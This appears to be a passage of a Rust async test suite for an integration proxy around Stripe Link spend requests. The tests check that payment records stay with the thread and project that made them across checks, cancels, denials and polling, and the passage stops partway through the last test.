    assert_eq!(&told["pill_ask_id"], ask, "{told}");
    let paid = link_row(w, "outward_action", &told["pill_outward_id"]);
    assert_eq!((&paid["thread"], &paid["status"], &paid["counterparty"]), (&json!(second), &json!("open"), &json!("Another Shop")), "{paid}");
    assert_eq!(paid["references"], json!([id, "25.00 USD", "Link account Work", "csmrpd_work", format!("https://app.link.com/approve/{id}")]), "{paid}");
    paid
}

/// Where request `id` stands, as the account of the thread that asked prints it:
/// with a merchant and a card of its own.
fn link_firsts_word(id: &str, status: &str) -> Value {
    let mut word = if status == "requires_action" { link_step_up(id) } else { json!({ "id": id, "status": status, "amount": 2_500, "currency": "usd", "merchant_name": "Example Shop" }) };
    word["payment_method_id"] = json!("csmrpd_card1");
    word
}

/// The member checks a request nobody follows (its watch ended, or the hub
/// restarted), found from its ask alone. A payment another thread of the
/// project made is told where it stands, and keeps whose it is, its merchant,
/// account and card. With none there, or the asking thread's own, it is
/// written whole, as that thread's.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn the_members_check_of_a_link_request_nobody_follows_writes_over_no_other_threads_payment() {
    let mut w = link_world("integrations-proxy-link-check-beside").await;
    let [first, second] = link_one_project(&mut w).await;
    let ends = [("lsrq_640", "approved", "resolved"), ("lsrq_641", "canceled", "cancelled"), ("lsrq_642", "requires_action", "open")];
    let mut asks = Vec::new();
    for (id, ..) in ends {
        asks.push(link_asked_unpaid(&mut w, id, &first).await);
    }
    let unpaid = link_asked_unpaid(&mut w, "lsrq_643", &first).await;
    let own = link_call(&mut w, "retrieve", "lsrq_644", link_pending("lsrq_644", &json!(2_500), "usd")).await;
    link_left_alone(&mut w, "their watches ended at their first look").await;
    let mut theirs = Vec::new();
    for ((id, ..), ask) in ends.into_iter().zip(asks) {
        let paid = link_paid_by_another(&mut w, id, &ask, &second).await;
        theirs.push((ask, paid));
    }
    link_left_alone(&mut w, "and so did those of the other's calls").await;

    for ((id, status, stands), (ask, before)) in ends.into_iter().zip(&theirs) {
        assert_eq!(link_checked(&mut w, ask, &[link_firsts_word(id, status)]).await, (status.to_owned(), stands != "open"), "{id}");
        let after = link_row(&mut w, "outward_action", &before["id"]);
        link_stays_the_firsts(&after, before);
        assert_eq!((&after["status"], &after["summary"]), (&json!(stands), &json!(format!("Stripe Link spend request {}, 25.00 USD, Another Shop", status.replace('_', " ")))), "{after}");
        assert_eq!(link_payments(&mut w, id).len(), 1, "{id}: one payment");
    }

    for (id, ask) in [("lsrq_643", &unpaid), ("lsrq_644", &own["pill_ask_id"])] {
        assert_eq!(link_checked(&mut w, ask, &[link_firsts_word(id, "approved")]).await, ("approved".to_owned(), true), "{id}");
        let [paid] = &link_payments(&mut w, id)[..] else { panic!("{id}: not one payment") };
        assert_eq!((&paid["thread"], &paid["status"], &paid["counterparty"]), (&json!(first), &json!("resolved"), &json!("Example Shop")), "{paid}");
        assert_eq!(paid["references"], json!([id, "25.00 USD", "Link account Personal", "csmrpd_card1"]), "{paid}");
    }
    link_left_alone(&mut w, "nothing is owed").await;
}

/// The thread that asked, in its own next call, once another of its project made
/// the payment: that says where it stands, and keeps whose it is, its merchant,
/// account and card. No later look of the hub's writes anything else there.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn the_asking_threads_own_next_link_call_writes_over_no_other_threads_payment() {
    let mut w = link_world("integrations-proxy-link-asker-beside").await;
    let [first, second] = link_one_project(&mut w).await;
    let ends = [("lsrq_650", "approved", "resolved"), ("lsrq_651", "canceled", "cancelled"), ("lsrq_652", "requires_action", "open")];
    let mut theirs = Vec::new();
    for (id, ..) in ends {
        let ask = link_asked_unpaid(&mut w, id, &first).await;
        link_left_alone(&mut w, "its watch ended at its first look").await;
        let paid = link_paid_by_another(&mut w, id, &ask, &second).await;
        theirs.push((ask, paid));
    }
    link_left_alone(&mut w, "and so did those of the other's calls").await;

    w.thread = first;
    for ((id, status, stands), (ask, before)) in ends.into_iter().zip(&theirs) {
        let told = link_call(&mut w, "retrieve", id, link_firsts_word(id, status)).await;
        assert_eq!((&told["pill_ask_id"], &told["pill_outward_id"]), (ask, &before["id"]), "{told}");
        let after = link_row(&mut w, "outward_action", &before["id"]);
        link_stays_the_firsts(&after, before);
        assert_eq!((&after["status"], &after["summary"]), (&json!(stands), &json!(format!("Stripe Link spend request {}, 25.00 USD, Another Shop", status.replace('_', " ")))), "{after}");
        assert_eq!(link_payments(&mut w, id).len(), 1, "{id}: one payment");
    }
    link_left_alone(&mut w, "nothing is owed").await;
}

/// The same of a request the member denied, Link not saying what came of it, and
/// then the thread's own cancel: the other's payment is told that it ended, and
/// nothing else, and so the ask is over.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn the_asking_threads_cancel_of_a_denied_link_request_writes_over_no_other_threads_payment() {
    let mut w = link_world("integrations-proxy-link-asker-denied").await;
    let [first, second] = link_one_project(&mut w).await;
    let id = "lsrq_653";
    let ask = link_asked_unpaid(&mut w, id, &first).await;
    link_left_alone(&mut w, "its watch ended at its first look").await;
    let before = link_paid_by_another(&mut w, id, &ask, &second).await;
    link_left_alone(&mut w, "and so did that of the other's call").await;
    link_deny(&mut w, &ask, id, &[Value::Null, Value::Null]).await;
    wait("what came of the no", QUICK, || link_row(&mut w, "outward_action", &before["id"])["summary"].as_str().is_some_and(|s| s.contains("not confirmed")).then_some(()));

    w.thread = first;
    let told = link_call(&mut w, "cancel", id, link_firsts_word(id, "canceled")).await;
    assert_eq!(told["pill_outward_id"], before["id"], "{told}");
    let after = link_row(&mut w, "outward_action", &before["id"]);
    link_stays_the_firsts(&after, &before);
    assert_eq!((&after["status"], &after["summary"]), (&json!("cancelled"), &json!("Stripe Link spend request canceled, 25.00 USD, Another Shop")), "{after}");
    assert_eq!(link_payments(&mut w, id).len(), 1, "one payment");
    assert_eq!(link_checked(&mut w, &ask, &[]).await, ("denied".to_owned(), true), "over, and nobody is asked");
}

/// The same while whose the payment is cannot be read: the member is told that
/// it was not kept, nothing is written, and it is owed until the payment can be
/// read, and is found to be the other thread's.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn the_members_check_of_a_link_request_whose_payment_cannot_be_read_writes_nothing_until_it_can() {
    let mut w = link_world("integrations-proxy-link-check-unread").await;
    let [first, second] = link_one_project(&mut w).await;
    let id = "lsrq_645";
    let ask = link_asked_unpaid(&mut w, id, &first).await;
    link_left_alone(&mut w, "its watch ended at its first look").await;
    let before = link_paid_by_another(&mut w, id, &ask, &second).await;
    link_left_alone(&mut w, "and so did that of the other's call").await;

    let unread = PaymentsUnread::of(&mut w, id).await;
    let word = link_firsts_word(id, "canceled");
    let checked = link_check(&w, ask.as_str().unwrap());
    link_says(&mut w, &word).await;
    let why = checked.await.unwrap().expect_err("not kept");
    assert!(why.contains("was not kept on its payment"), "{why}");
    let look = link_looks(&mut w, id, "its payment is owed its end").await;
    link_ran(&mut w, &look, &word).await;
    let look = link_looks(&mut w, id, "its payment is owed its end still").await;
    assert_eq!((unread.made(id), link_row(&mut w, "outward_action", &before["id"])), (1, before.clone()), "nothing is written on a guess");
    unread.over();
    link_ran(&mut w, &look, &word).await;
    let after = wait("its payment", QUICK, || Some(link_row(&mut w, "outward_action", &before["id"])).filter(|row| row["status"] == "cancelled"));
    link_stays_the_firsts(&after, &before);
    assert_eq!(after["summary"], "Stripe Link spend request canceled, 25.00 USD, Another Shop", "{after}");
    link_left_alone(&mut w, "nothing more is owed").await;
    assert_eq!(link_payments(&mut w, id), [after], "one payment");
}

/// What another project's thread recorded as the payment of a request is not
/// the member's check's to write: neither where it stands, nor what it is for.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn the_members_check_of_a_link_request_is_never_written_on_another_projects_payment() {
    let mut w = link_world("integrations-proxy-link-check-across").await;
    let [first, second] = link_two_projects(&mut w).await;
    let ends = [("lsrq_646", "approved"), ("lsrq_647", "canceled"), ("lsrq_648", "requires_action")];
    let mut theirs = Vec::new();
    for (id, _) in ends {
        let ask = link_asked_unpaid(&mut w, id, &first).await;
        w.thread = second.clone();
        let recorded = w.call("outward_record", json!({ "kind": "payment", "counterparty": "B's supplier", "references": [id, "B's own note"], "summary": "B's own words" })).await;
        assert!(w.result(&recorded).await.error.is_none());
        theirs.push((ask, link_payments(&mut w, id)));
    }
    link_left_alone(&mut w, "their watches ended at their first look").await;
    for ((id, status), (ask, before)) in ends.into_iter().zip(&theirs) {
        assert_eq!(link_checked(&mut w, ask, &[link_firsts_word(id, status)]).await, (status.to_owned(), status != "requires_action"), "{id}");
        assert_eq!(&link_payments(&mut w, id), before, "{id}: theirs alone, as it was");
    }
    link_left_alone(&mut w, "nothing is owed").await;
}

/// A look that outlives its follow, of a payment that is known: what the
/// record did not take of it is sent again with the merchant its payment names.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_late_look_sent_again_goes_on_naming_the_merchant_its_link_payment_does() {
    let mut w = link_world("integrations-proxy-link-payment-late-merchant").await;
    let [first, second] = link_one_project(&mut w).await;
    let id = "lsrq_623";
    let (asked, look) = link_followed(&mut w, id).await;
    // Names no merchant, so the line says what was known of it before.
    w.thread = second;
    link_call_with(&mut w, "work", "retrieve", id, json!({ "id": id, "status": "approved", "amount": 2_500, "currency": "usd" })).await;
    let before = link_row(&mut w, "outward_action", &asked["pill_outward_id"]);
    assert_eq!((&before["thread"], &before["status"], &before["summary"]), (&json!(first), &json!("resolved"), &json!("Stripe Link spend request approved, 25.00 USD, Example Shop")), "{before}");

    let done = json!({ "id": id, "status": "completed", "amount": 2_500, "currency": "usd" });
    let busy = AskBusy::action(&w, &before["id"]);
    link_ran(&mut w, &look, &done).await;
    let look = link_looks(&mut w, id, "its payment is owed its end").await;
    assert_eq!(link_row(&mut w, "outward_action", &before["id"]), before, "not taken");
    busy.over();
    link_ran(&mut w, &look, &done).await;
    let look = link_looks(&mut w, id, "its payment is owed its end").await;
    link_ran(&mut w, &look, &done).await;
    link_left_alone(&mut w, "nothing more is owed").await;
    let paid = link_row(&mut w, "outward_action", &before["id"]);
    assert_eq!(paid["summary"], "Stripe Link spend request completed, 25.00 USD, Example Shop", "{paid}");
    assert_eq!((&paid["references"], &paid["counterparty"]), (&before["references"], &before["counterparty"]), "{paid}");
    assert_eq!(link_payments(&mut w, id).len(), 1);
}

/// A payment the record took no write of, whose follow the member's yes in
/// Inbox ends while the hub's look is still out: that look makes it, and it
/// names the merchant the thread's own call did.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_link_payment_made_after_its_follow_names_the_merchant_its_thread_did() {
    let mut w = link_world("integrations-proxy-link-payment-late-made").await;
    let id = "lsrq_624";
    let busy = AskBusy::actions(&w);
    let (asked, look) = link_followed(&mut w, id).await;
    assert_eq!(asked.get("pill_outward_id"), None, "{asked}");
    busy.over();
    w.client.done("ask.answer", json!({ "ask": asked["pill_ask_id"], "part": "spend", "value": { "kind": "yes" }, "through": "the app" }));
    // The hub is told of the answer behind it, and follows the request no more.
    tokio::time::sleep(Duration::from_secs(1)).await;
    link_ran(&mut w, &look, &json!({ "id": id, "status": "approved", "amount": 2_500, "currency": "usd" })).await;
    let paid = wait("its payment", QUICK, || link_payments(&mut w, id).into_iter().find(|row| row["status"] == "resolved"));
    assert_eq!((&paid["thread"], &paid["counterparty"]), (&json!(w.thread), &json!("Example Shop")), "{paid}");
    assert_eq!(paid["references"], json!([id, "25.00 USD", "Link account Personal"]), "{paid}");
    link_left_alone(&mut w, "nothing more is owed").await;
    assert_eq!(link_payments(&mut w, id).len(), 1, "made once");
}

/// Another thread that may write a request's payment, and pays with another
/// account, brings word that the request waits: the payment says so, and goes
/// on naming the account, the card and the merchant its own thread gave it.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn another_threads_word_that_a_link_request_waits_renames_nothing_on_its_payment() {
    let mut w = link_world("integrations-proxy-link-payment-waits-across").await;
    let work = w.client.created("integration.profile_add", json!({ "integration_id": "stripe-link", "name": "Work", "slug": "work", "provider": "payments", "capability_tier": "admin" }));
    w.hub.signed_in(&work);
    for (id, followed) in [("lsrq_547", false), ("lsrq_548", true)] {
        let mut pending = link_pending(id, &json!(2_500), "usd");
        pending["payment_method_id"] = json!("csmrpd_card1");
        if followed {
            pending.as_object_mut().unwrap().remove("expires_at");
        }
        let asked = link_call(&mut w, "retrieve", id, pending).await;
        let look = if followed {
            Some(link_looks(&mut w, id, "the follow's look").await)
        } else {
            link_left_alone(&mut w, "its watch ended at its first look").await;
            None
        };
        let before = link_row(&mut w, "outward_action", &asked["pill_outward_id"]);
        let references = before["references"].to_string();
        assert!(references.contains("Link account Personal") && references.contains("csmrpd_card1") && before["counterparty"] == "Example Shop", "{before}");

        let first = link_second_thread(&mut w).await;
        let mut waits = link_step_up(id);
        waits["merchant_name"] = json!("Another Shop");
        if followed {
            waits.as_object_mut().unwrap().remove("expires_at");
        }
        let told = link_call_with(&mut w, "work", "retrieve", id, waits.clone()).await;
        assert_eq!((&told["pill_ask_id"], &told["pill_outward_id"]), (&asked["pill_ask_id"], &asked["pill_outward_id"]), "{told}");
        let kept = |w: &mut World, says: &str| {
            let action = wait(says, QUICK, || Some(link_row(w, "outward_action", &before["id"])).filter(|row| row["summary"].as_str().is_some_and(|s| s.contains(says))));
            assert_eq!((&action["references"], &action["counterparty"], &action["status"]), (&before["references"], &before["counterparty"], &json!("open")), "{action}");
        };
        kept(&mut w, "requires action");
        if let Some(look) = look {
            waits["status"] = json!("pending_approval");
            link_ran(&mut w, &look, &waits).await;
            kept(&mut w, "pending approval");
        }
        w.thread = first;
    }
}

/// A payment another project's thread may not see is never named to it,
/// whatever it is told of the request: what waits, printed short or whole, what
/// could not be looked into, what is answered already or denied.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_link_payment_is_named_only_to_a_thread_that_may_see_it() {
    let mut w = link_world("integrations-proxy-link-payment-named").await;
    let [first, second] = link_two_projects(&mut w).await;
    let (id, denied) = ("lsrq_541", "lsrq_542");
    w.thread = first;
    let asked = link_call(&mut w, "retrieve", id, link_pending(id, &json!(2_500), "usd")).await;
    let refused = link_call(&mut w, "retrieve", denied, link_pending(denied, &json!(2_500), "usd")).await;
    let before = link_row(&mut w, "outward_action", &asked["pill_outward_id"]);
    link_left_alone(&mut w, "their watches ended at their first look").await;
    link_deny(&mut w, &refused["pill_ask_id"], denied, &[Value::Null, Value::Null]).await;

    w.thread = second;
    let mut named = Vec::new();
    let mut judge = |why: &str, told: &Value| {
        if let Some(action) = told.get("pill_outward_id") {
            named.push(format!("{why}: {action}"));
        }
    };
    let waits = link_pending(id, &json!(2_500), "usd");
    judge("whole", &link_call(&mut w, "retrieve", id, waits.clone()).await);
    judge("short, and followed", &link_call(&mut w, "retrieve", id, json!({ "id": id })).await);
    link_left_alone(&mut w, "followed until its lapse alone").await;
    // Not to be looked into, and then found by the hub's own looks.
    let told = link_call_unseen(&mut w, id, json!({ "id": id, "status": "approved" })).await;
    assert_eq!(told["pill_hold"], "yes_unconfirmed", "{told}");
    judge("unseen", &told);
    for _ in 0..2 {
        link_says(&mut w, &json!({ "id": id, "status": "approved", "amount": 2_500, "currency": "usd" })).await;
    }
    let action = wait("its payment", QUICK, || Some(link_row(&mut w, "outward_action", &before["id"])).filter(|row| row["status"] == "resolved"));
    assert_eq!((&action["references"], &action["counterparty"]), (&before["references"], &before["counterparty"]), "{action}");
    let told = link_call(&mut w, "retrieve", id, waits).await;
    assert_eq!(told["pill_ask_id"], asked["pill_ask_id"], "{told}");
    judge("answered", &told);
    judge("denied", &link_call(&mut w, "retrieve", denied, link_pending(denied, &json!(2_500), "usd")).await);
    link_says(&mut w, &json!({ "id": denied, "status": "canceled" })).await;
    wait("the other's payment", QUICK, || (link_row(&mut w, "outward_action", &refused["pill_outward_id"])["status"] == "cancelled").then_some(()));
    assert!(named.is_empty(), "{}", named.join("\n"));
}

/// A payment the record refuses a follow for good (another project's) is not
/// written at each look, though its thread could since; the member's check
/// tries once more, and what it wrote is followed on.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_link_payment_refused_for_good_is_not_written_at_each_look() {
    let mut w = link_world("integrations-proxy-link-payment-refused").await;
    let [first, second] = link_two_projects(&mut w).await;
    let id = "lsrq_543";
    w.thread = first;
    let recorded = w.call("outward_record", json!({ "kind": "payment", "counterparty": "A's supplier", "references": [id], "summary": "A's own words" })).await;
    assert!(w.result(&recorded).await.error.is_none());
    let rows = w.client.get("rows", json!({ "kind": "outward_action" }));
    let theirs = rows.as_array().unwrap().iter().find(|r| r["row"]["references"][0] == id).unwrap_or_else(|| panic!("{rows}"))["row"]["id"].clone();
    let theirs = link_row(&mut w, "outward_action", &theirs);

    w.thread = second.clone();
    let (asked, look) = link_followed(&mut w, id).await;
    assert_eq!(asked.get("pill_outward_id"), None, "{asked}");
    link_ran(&mut w, &look, &link_step_up(id)).await;
    let look = link_looks(&mut w, id, "followed on").await;
    assert_eq!(link_row(&mut w, "outward_action", &theirs["id"]), theirs, "refused");
    w.client.done("thread.move", json!({ "thread": second, "project": theirs["project"] }));
    link_ran(&mut w, &look, &link_pending(id, &json!(2_500), "usd")).await;
    let _look = link_looks(&mut w, id, "followed on still").await;
    assert_eq!(link_row(&mut w, "ask", &asked["pill_ask_id"])["parts"][0]["spec"]["approval_status"], "pending_approval", "the look was taken");
    assert_eq!(link_row(&mut w, "outward_action", &theirs["id"]), theirs, "not tried again");

    let checked = link_check(&w, asked["pill_ask_id"].as_str().unwrap());
    let look = link_looks(&mut w, id, "the member's check").await;
    link_ran(&mut w, &look, &link_step_up(id)).await;
    checked.await.unwrap().expect("checked");
    let action = link_row(&mut w, "outward_action", &theirs["id"]);
    assert!(action["summary"].as_str().unwrap().contains("requires action"), "tried at the member's word: {action}");
}

/// A request that waits on a step-up, as Link prints it whole.
fn link_step_up(id: &str) -> Value {
    let mut printed = link_pending(id, &json!(2_500), "usd");
    printed["status"] = json!("requires_action");
    printed["next_action"] = json!({ "type": "ssn_verification", "display_message": "Verify who you are." });
    printed
}

/// What a run told to print less leaves of a request that waits.
fn link_shorts(id: &str) -> [Value; 5] {
    [
        json!({ "id": id }),
        json!({ "id": id, "status": "pending_approval" }),
        json!({ "id": id, "status": "requires_action" }),
        json!({ "id": id, "status": "pending_approval", "amount": 2_500, "currency": "usd" }),
        json!({ "id": id, "amount": 2_500, "currency": "usd" }),
    ]
}

/// A word that leaves out some of a request that waits (`--filter-output`)
/// is written over neither its ask, which goes on saying what it waits on,
/// nor its payment, which goes on saying its amount and page: with nobody
/// following it, the hub looks for itself, and goes by that. One printed whole
/// moves them on.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_short_word_writes_over_nothing_a_waiting_link_request_says() {
    let mut w = link_world("integrations-proxy-link-short-kept").await;
    let id = "lsrq_515";
    let step_up = link_step_up(id);
    let asked = link_call(&mut w, "retrieve", id, step_up.clone()).await;
    link_left_alone(&mut w, "its watch ended at its first look").await;
    let (ask, action) = (link_row(&mut w, "ask", &asked["pill_ask_id"]), link_row(&mut w, "outward_action", &asked["pill_outward_id"]));
    assert_eq!(ask["parts"][0]["spec"]["next_action"]["kind"], "ssn_verification", "{ask}");
    assert!(action["references"].to_string().contains("25.00 USD") && action["references"].to_string().contains("https://app.link.com/approve/"), "{action}");
    for short in link_shorts(id) {
        let told = link_call_looked_into(&mut w, "retrieve", id, short.clone(), step_up.clone()).await;
        assert_eq!((&told["pill_ask_id"], &told["pill_outward_id"], told.get("pill_hold"), told["pill_auto_resume"].as_bool()), (&asked["pill_ask_id"], &asked["pill_outward_id"], None, Some(true)), "{short}: {told}");
        assert_eq!(link_row(&mut w, "ask", &asked["pill_ask_id"])["parts"], ask["parts"], "{short}");
        assert_eq!(link_row(&mut w, "outward_action", &asked["pill_outward_id"]), action, "{short}");
        link_left_alone(&mut w, "its watch ended at its first look").await;
    }
    let whole = [link_pending(id, &json!(2_500), "usd"), link_step_up(id), json!({ "id": id, "status": "created", "amount": 2_500, "currency": "usd" })];
    for whole in whole {
        link_call(&mut w, "retrieve", id, whole.clone()).await;
        let spec = link_row(&mut w, "ask", &asked["pill_ask_id"])["parts"][0]["spec"].clone();
        assert_eq!((&spec["approval_status"], spec["next_action"]["kind"].as_str()), (&whole["status"], whole["next_action"]["type"].as_str()), "{whole}");
        let said = whole["status"].as_str().unwrap().replace('_', " ");
        assert!(link_row(&mut w, "outward_action", &asked["pill_outward_id"])["summary"].as_str().unwrap().contains(&said), "{whole}");
    }

    // With no ask: its payment is made of whatever is said first, and what
    // says less after is not written over it.
    let id = "lsrq_516";
    let first = link_call(&mut w, "create", id, json!({ "id": id })).await;
    assert!(first["pill_outward_id"].is_string() && first.get("pill_ask_id").is_none(), "{first}");
    link_call(&mut w, "retrieve", id, json!({ "id": id, "status": "created", "amount": 2_500, "currency": "usd" })).await;
    let action = link_row(&mut w, "outward_action", &first["pill_outward_id"]);
    assert_eq!(action["references"][1], "25.00 USD", "{action}");
    // Nobody is asked about it yet, so the hub looks: it could not.
    let told = link_call_unseen(&mut w, id, json!({ "id": id, "status": "pending_approval" })).await;
    assert_eq!((&told["pill_outward_id"], told["pill_hold"].as_str()), (&first["pill_outward_id"], Some("amount_unreadable")), "{told}");
    assert_eq!(link_row(&mut w, "outward_action", &first["pill_outward_id"]), action);
}

/// The same of a request that is followed: nothing is written, not until the
/// next look either, and it is followed on. Its ask withdrawn, it is not.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_short_word_writes_over_nothing_a_followed_link_request_says() {
    let mut w = link_world("integrations-proxy-link-short-kept-followed").await;
    let id = "lsrq_517";
    let mut step_up = link_step_up(id);
    step_up.as_object_mut().unwrap().remove("expires_at");
    let (asked, look) = link_followed(&mut w, id).await;
    link_ran(&mut w, &look, &step_up).await;
    let action = wait("its payment says so", QUICK, || Some(link_row(&mut w, "outward_action", &asked["pill_outward_id"])).filter(|row| row["summary"].as_str().is_some_and(|s| s.contains("requires action"))));
    let ask = link_row(&mut w, "ask", &asked["pill_ask_id"]);
    assert_eq!(ask["parts"][0]["spec"]["next_action"]["kind"], "ssn_verification", "{ask}");
    for short in link_shorts(id) {
        let told = link_short_word(&mut w, id, &short, &step_up).await;
        assert_eq!((&told["pill_ask_id"], &told["pill_outward_id"], told["pill_auto_resume"].as_bool(), told.get("pill_hold")), (&asked["pill_ask_id"], &asked["pill_outward_id"], Some(true), None), "{short}: {told}");
        assert_eq!(link_row(&mut w, "ask", &asked["pill_ask_id"])["parts"], ask["parts"], "{short}");
        assert_eq!(link_row(&mut w, "outward_action", &asked["pill_outward_id"]), action, "{short}");
    }
    let _look = link_looks(&mut w, id, "followed on").await;
    w.client.done("ask.withdraw", json!({ "ask": asked["pill_ask_id"] }));
    let told = link_call(&mut w, "retrieve", id, json!({ "id": id })).await;
    assert_eq!((told.get("pill_auto_resume"), told.get("pill_hold")), (None, None), "nothing to wait on: {told}");
    assert_eq!(link_asks(&mut w, id), 1, "nor is it asked again");
}

/// A follow whose request said when it lapses ends then: a word that leaves
/// the lapse out does not put it off.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_short_word_never_puts_off_the_end_of_a_link_follow() {
    let mut w = link_world("integrations-proxy-link-short-lapse").await;
    let id = "lsrq_518";
    // Ten seconds left: two looks at most.
    let mut pending = link_pending(id, &json!(2_500), "usd");
    pending["expires_at"] = json!(now_ms() - 20_000);
    link_call(&mut w, "retrieve", id, pending.clone()).await;
    let up = tokio::time::Instant::now() + Duration::from_secs(11);
    let told = link_short_word(&mut w, id, &json!({ "id": id, "status": "pending_approval" }), &pending).await;
    assert_eq!(told["pill_auto_resume"], true, "followed on: {told}");
    while let Ok(look) = tokio::time::timeout_at(up, w.studio.until("a look", order_of)).await {
        link_ran(&mut w, &look, &pending).await;
    }
    link_left_alone(&mut w, "its time is up").await;
}

/// A denied request that Link let through and then did cancel, its thread
/// moved to a project since: the record never takes that thread's word on the
/// payment again, so the hub's own puts it right, and the ask says no longer
/// that it was not cancelled. Found by the member's check, or by another
/// thread's cancel; and not before the record takes the hub's word, which says
/// where it stands and nothing else.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_denied_link_request_whose_payment_is_out_of_its_threads_reach_is_over_all_the_same() {
    let mut w = link_world("integrations-proxy-link-denied-moved").await;
    let mut denied = Vec::new();
    for id in ["lsrq_519", "lsrq_520"] {
        let asked = link_call(&mut w, "retrieve", id, link_pending(id, &json!(2_500), "usd")).await;
        link_left_alone(&mut w, "its watch ended at its first look").await;
        link_deny(&mut w, &asked["pill_ask_id"], id, &[Value::Null, json!({ "id": id, "status": "approved", "amount": 2_500, "currency": "usd" })]).await;
        link_denied(&mut w, &asked["pill_ask_id"], &asked["pill_outward_id"], Some("not_cancelled"), "open");
        denied.push(asked);
    }
    let asker = link_second_thread(&mut w).await;
    let project = w.client.created("project.create", json!({ "name": "Elsewhere" }));
    w.client.done("thread.move", json!({ "thread": asker, "project": project }));
    let actions: Vec<Value> = denied.iter().map(|asked| link_row(&mut w, "outward_action", &asked["pill_outward_id"])).collect();

    let canceled = |id: &str| json!({ "id": id, "status": "canceled" });
    let busy = AskBusy::action(&w, &denied[0]["pill_outward_id"]);
    assert_eq!(link_checked(&mut w, &denied[0]["pill_ask_id"], &[canceled("lsrq_519")]).await, ("canceled".to_owned(), true));
    link_denied(&mut w, &denied[0]["pill_ask_id"], &denied[0]["pill_outward_id"], Some("not_cancelled"), "open");
    busy.over();
    assert_eq!(link_checked(&mut w, &denied[0]["pill_ask_id"], &[canceled("lsrq_519")]).await, ("canceled".to_owned(), true));
    let told = link_call(&mut w, "cancel", "lsrq_520", canceled("lsrq_520")).await;
    assert_eq!(told["pill_outward_id"], denied[1]["pill_outward_id"], "{told}");
    for (asked, before) in denied.iter().zip(&actions) {
        link_denied(&mut w, &asked["pill_ask_id"], &asked["pill_outward_id"], None, "cancelled");
        let action = link_row(&mut w, "outward_action", &asked["pill_outward_id"]);
        assert_eq!((&action["counterparty"], &action["references"]), (&before["counterparty"], &before["references"]), "{action}");
        assert_eq!(link_checked(&mut w, &asked["pill_ask_id"], &[]).await, ("denied".to_owned(), true), "over, and nobody is asked");
    }
}

/// A payment one project's thread recorded that names a request of another's:
/// whatever Link tells the other project's thread of that request, on its own
/// calls, the hub's looks or the member's no, is never written there, and that
/// thread is never told of it.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_link_request_is_never_written_on_another_projects_payment() {
    let mut w = link_world("integrations-proxy-link-two-projects").await;
    let project = w.client.created("project.create", json!({ "name": "Project A" }));
    let first = w.thread.clone();
    w.client.done("thread.move", json!({ "thread": first, "project": project }));
    let mut theirs = Vec::new();
    for id in ["lsrq_527", "lsrq_528"] {
        let recorded = w.call("outward_record", json!({ "kind": "payment", "counterparty": "A's supplier", "references": [id, "A's own note"], "summary": "A's own words" })).await;
        let recorded = w.result(&recorded).await;
        assert!(recorded.error.is_none(), "{recorded:?}");
        let rows = w.client.get("rows", json!({ "kind": "outward_action" }));
        let action = rows.as_array().unwrap().iter().find(|r| r["row"]["references"][0] == id).unwrap_or_else(|| panic!("{rows}"))["row"]["id"].clone();
        let action = link_row(&mut w, "outward_action", &action);
        assert_eq!((&action["project"], &action["thread"]), (&json!(project), &json!(first)), "{action}");
        theirs.push(action);
    }
    link_second_thread(&mut w).await;
    let project = w.client.created("project.create", json!({ "name": "Project B" }));
    let second = w.thread.clone();
    w.client.done("thread.move", json!({ "thread": second, "project": project }));
    w.client.done("integration.set_access", json!({ "place": { "kind": "project", "project": project }, "integration_id": "stripe-link", "all_profiles": true, "max_capability_tier": "standard" }));

    // Each way it could be written is gone through before any is judged.
    let mut wrong = Vec::new();
    let mut judge = |w: &mut World, when: &str, theirs: &Value, told: Option<&Value>| {
        let now = link_row(w, "outward_action", &theirs["id"]);
        if now != *theirs {
            wrong.push(format!("{when}: written over: {now}"));
        }
        if let Some(named) = told.and_then(|told| told.get("pill_outward_id")) {
            wrong.push(format!("{when}: named {named}"));
        }
    };
    let id = "lsrq_527";
    let asked = link_call(&mut w, "retrieve", id, link_pending(id, &json!(2_500), "usd")).await;
    assert_eq!(link_row(&mut w, "ask", &asked["pill_ask_id"])["thread"], json!(second), "{asked}");
    judge(&mut w, "a call", &theirs[0], Some(&asked));
    link_left_alone(&mut w, "its watch ended at its first look").await;
    link_deny(&mut w, &asked["pill_ask_id"], id, &[json!({ "id": id, "status": "canceled" })]).await;
    wait("the ask says it is over", QUICK, || (link_row(&mut w, "ask", &asked["pill_ask_id"])["parts"][0]["spec"]["approval_status"] == "denied").then_some(()));
    judge(&mut w, "the member's no", &theirs[0], None);
    let told = link_call(&mut w, "cancel", id, json!({ "id": id, "status": "canceled" })).await;
    judge(&mut w, "a cancel after it", &theirs[0], Some(&told));

    let id = "lsrq_528";
    let (asked, look) = link_followed(&mut w, id).await;
    judge(&mut w, "a followed call", &theirs[1], Some(&asked));
    link_ran(&mut w, &look, &link_step_up(id)).await;
    let _look = link_looks(&mut w, id, "followed on").await;
    assert_eq!(link_row(&mut w, "ask", &asked["pill_ask_id"])["parts"][0]["spec"]["next_action"]["kind"], "ssn_verification", "the look was taken");
    judge(&mut w, "the hub's look", &theirs[1], None);
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// A denied request that Link says is over, while the record does not take
/// that on its action: the ask does not say it is over either, so the member's
/// check cancels it again and puts its action right. Found by the no itself,
/// or by the thread's own cancel.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_denied_link_request_is_over_only_once_its_payment_says_so() {
    let mut w = link_world("integrations-proxy-link-denied-unkept").await;
    for (id, by_thread) in [("lsrq_495", false), ("lsrq_496", true)] {
